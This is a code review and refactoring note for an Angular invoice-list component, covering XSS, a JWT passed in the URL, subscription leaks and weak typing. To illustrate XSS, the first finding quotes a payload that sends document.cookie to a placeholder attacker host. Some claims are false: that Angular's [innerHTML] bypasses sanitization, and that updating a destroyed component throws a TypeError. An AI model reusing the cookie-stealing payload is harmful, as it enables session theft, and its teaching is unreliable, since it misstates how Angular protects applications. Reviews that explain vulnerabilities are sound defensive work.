# Code Review and Refactoring (REVIEW.md)

This document contains a Code Review of the legacy `InvoiceListComponent` and details an incremental, safe refactoring path for the two most critical issues identified.

---

## 1. Code Review Report

Below is the list of issues identified in the legacy `InvoiceListComponent`, ordered by severity:

### [CRITICAL BLOCKER] 1. Stored XSS (Cross-Site Scripting) Vulnerability
*   **Code line**: `<span [innerHTML]="inv.supplierName"></span>`
*   **Description**: Binding values directly through `[innerHTML]` instructs Angular to bypass its default HTML sanitization. If a malicious supplier inputs their name as a payload (e.g., `<img src=x onerror="fetch('https://evil.server/steal?cookie=' + document.cookie)">`), this script executes in the browser of any user opening the invoices list (e.g., financier or system admin).
*   **Recommendation**: Replace with standard interpolation `<span>{{ inv.supplierName }}</span>`, which encodes HTML special characters by default.

### [CRITICAL BLOCKER] 2. JWT Access Token Leak in URL
*   **Code line**: `this.http.get('https://api.scf.example/invoices?token=' + token)`
*   **Description**: Passing authentication secrets (JWT) as query parameters in GET requests is a dangerous practice. URLs are saved in browser history, proxy log outputs, backend application logs, and are sent in the `Referer` header to external websites.
*   **Recommendation**: Transmit the token securely in the `Authorization: Bearer <token>` header, ideally utilizing an HTTP Interceptor.

### [BLOCKED / STATE ISSUE] 3. Memory Leaks due to Unmanaged Subscriptions
*   **Code line**: `this.http.get(...).subscribe(...)` and `this.http.post(...).subscribe(...)`
*   **Description**: HTTP requests are subscribed to directly without any cleanup mechanism (e.g. `takeUntil`, `Subscription.unsubscribe()`, or the `async` pipe). If the user leaves the component before the HTTP requests complete, the subscription remains active. Resolving `this.loading = false` on a destroyed component instance throws a `TypeError`.
*   **Recommendation**: Chain the `take(1)` operator or use a `destroy$` subject notifier with `takeUntil`.

### [DESIGN ISSUE] 4. Lack of Type Safety (`any[]` and `any`)
*   **Code line**: `invoices: any[] = [];` and `finance(inv: any)`
*   **Description**: Using `any` disables TypeScript's compiler checks. Typographical errors (e.g. `inv.amont` instead of `inv.amount`) will pass build checks but fail at runtime in a financial transaction domain.
*   **Recommendation**: Import and bind a strong domain model interface (e.g., `InvoiceLegacy`).

### [DESIGN ISSUE] 5. Direct LocalStorage Access inside Component
*   **Code line**: `const token = localStorage.getItem('jwt');`
*   **Description**: Violates the single responsibility principle. Components should not manage storage engines or token retrievals directly.
*   **Recommendation**: Delegate credential resolution to an `AuthService`.

---

## 2. Refactoring the Two Worst Issues (Incremental Fix)

Below is the updated component code resolving the two most severe issues: **XSS Vulnerability** and **JWT Token Leak / Subscription Management**. The refactoring is designed to be backward-compatible, preserving current API endpoints and Redux stores without disrupting the application stability.

### Refactored Component:

```typescript
import { Component, OnInit, OnDestroy } from '@angular/core';
import { HttpClient, HttpHeaders } from '@angular/common/http';
import { Store } from '@ngrx/store';
import { Subject } from 'rxjs';
import { takeUntil } from 'rxjs/operators';

// Strong typings introduced, replacing 'any'
export interface InvoiceLegacy {
  id: string;
  supplierName: string;
  amount: number;
  status: 'DRAFT' | 'APPROVED' | 'FINANCING_REQUESTED' | 'FINANCED' | 'PAID' | 'REJECTED';
}

@Component({
  selector: 'app-invoice-list',
  template: `
    @if (loading) {
      <div>Loading...</div>
    }
    
    @for (inv of invoices; track inv.id) {
      <div>
        <!-- FIX 1: Safe interpolation instead of [innerHTML] (XSS Protection) -->
        <span>{{ inv.supplierName }}</span>
        <span>{{ inv.amount }}</span>
        
        @if (inv.status === 'APPROVED') {
          <button (click)="finance(inv)">
            Finance
          </button>
        }
      </div>
    }
  `,
})
export class InvoiceListComponent implements OnInit, OnDestroy {
  invoices: InvoiceLegacy[] = [];
  loading = false;
  
  // Safe subscription teardown notifier
  private destroy$ = new Subject<void>();
 
  constructor(
    private http: HttpClient, 
    private store: Store
  ) {}
 
  ngOnInit() {
    this.loadInvoices();
  }

  ngOnDestroy() {
    // Avoid memory leaks by triggering teardown signals
    this.destroy$.next();
    this.destroy$.complete();
  }

  private loadInvoices() {
    this.loading = true;
    const token = localStorage.getItem('jwt');

    // FIX 2: Move token from query parameters to safe HTTP Headers
    const headers = new HttpHeaders({
      'Authorization': `Bearer ${token}`
    });

    this.http
      .get<{ data: InvoiceLegacy[] }>('https://api.scf.example/invoices', { headers })
      .pipe(takeUntil(this.destroy$)) // Auto-unsubscribe on destroy
      .subscribe({
        next: (res) => {
          this.invoices = res.data;
          this.loading = false;
        },
        error: (err) => {
          console.error('Error fetching invoices:', err);
          this.loading = false;
        }
      });
  }
 
  finance(inv: InvoiceLegacy) {
    const token = localStorage.getItem('jwt');
    const headers = new HttpHeaders({
      'Authorization': `Bearer ${token}`
    });

    this.http
      .post('/api/finance', { id: inv.id }, { headers })
      .pipe(takeUntil(this.destroy$))
      .subscribe({
        next: () => {
          alert('Financed!');
          this.loadInvoices(); // Refresh the list
        },
        error: (err) => {
          console.error('Financing submission error:', err);
          alert('An error occurred during financing request submission.');
        }
      });
  }
}
```

### Benefits of the Refactored Code:
1.  **Security**: Eliminated XSS injection vectors and protected the transmission of JWT tokens.
2.  **Stability**: Handled asynchronous API errors gracefully and prevented memory leaks using `takeUntil`.
3.  **Backward Compatibility**: The component continues to interface with the existing HTTP backend API and does not require rewriting the global NgRx architecture.
